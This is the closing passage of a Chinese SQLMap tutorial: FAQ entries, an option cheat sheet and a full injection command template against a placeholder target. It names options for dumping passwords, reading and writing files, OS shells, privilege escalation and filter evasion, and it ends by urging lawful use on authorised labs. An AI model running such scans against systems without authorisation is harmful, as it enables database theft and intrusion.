- 仅用 `--dump`、`--dbs` 等只读选项
- 退出时执行 `--cleanup`

### Q6：会话文件占用大、想清空？

```bash
python sqlmap.py -u "..." --flush-session
```

或直接删除 `output/<host>/` 目录。

### Q7：如何只测试某个特定 payload？

```bash
--test-filter="boolean-based blind"
--test-skip="BENCHMARK"
```

### Q8：Python 2 / 3 兼容？

SQLMap 同时支持 Python 2.7 与 3.x，但官方推荐 Python 3.x。Windows 多版本环境下显式调用：

```bash
py -3 sqlmap.py -u "..."
```

### Q9：如何对接 CI/CD 自动化？

```bash
python sqlmap.py -u "..." \
  --batch \
  --answers="follow=N,commit=N" \
  --output-dir=./scan-results \
  --time-limit=600 \
  --flush-session
```

### Q10：如何学习更多？

- 官方 Wiki：https://github.com/sqlmapproject/sqlmap/wiki
- FAQ：https://github.com/sqlmapproject/sqlmap/wiki/FAQ
- 演示视频：https://www.youtube.com/user/inquisb/videos
- 截图集：https://github.com/sqlmapproject/sqlmap/wiki/Screenshots

---

## 附录 A：选项速查表

| 类别 | 常用选项 |
| --- | --- |
| 目标 | `-u` `-d` `-r` `-m` `-l` `-g` |
| 请求 | `--data` `--cookie` `--random-agent` `--proxy` `--tor` `--delay` |
| 优化 | `-o` `--threads` `--keep-alive` `--predict-output` |
| 注入 | `-p` `--skip` `--dbms` `--os` `--prefix` `--suffix` `--tamper` |
| 检测 | `--level` `--risk` `--string` `--text-only` `--smart` |
| 技术 | `--technique` `--time-sec` `--u-cols` `--dns-domain` |
| 枚举 | `-b` `--current-user` `--current-db` `--is-dba` `--users` `--passwords` `--dbs` `--tables` `--columns` `--dump` `--dump-all` `--schema` `--sql-shell` |
| 文件 | `--file-read` `--file-write` `--file-dest` |
| OS | `--os-shell` `--os-cmd` `--os-pwn` `--priv-esc` |
| 通用 | `--batch` `-v` `--flush-session` `--fresh-queries` `--output-dir` `--dump-format` `--crawl` `--forms` |
| 杂项 | `--wizard` `--update` `--list-tampers` `--dependencies` |

## 附录 B：完整命令模板

```bash
python sqlmap.py \
  -u "http://target.com/page.php?id=1" \
  --data="param1=value1&param2=value2" \
  --cookie="session=xxxx" \
  --random-agent \
  --level=3 --risk=2 \
  --dbms=mysql --os=linux \
  --technique=BEUSTQ \
  --tamper="space2comment,randomcase" \
  --threads=3 \
  --delay=1 \
  --batch \
  --output-dir=./output \
  --dump-format=HTML \
  --flush-session \
  -v 3
```

---

> 📌 **结语**：SQLMap 功能强大但请合规使用。本教程覆盖了 [sqlmap.conf](file:///c:/Users/Administrator/Desktop/SQLMap/sqlmap.conf) 中全部模块的选项，深入掌握的最佳方式是结合授权靶场（如 DVWA、SQLi-Labs）反复实践。
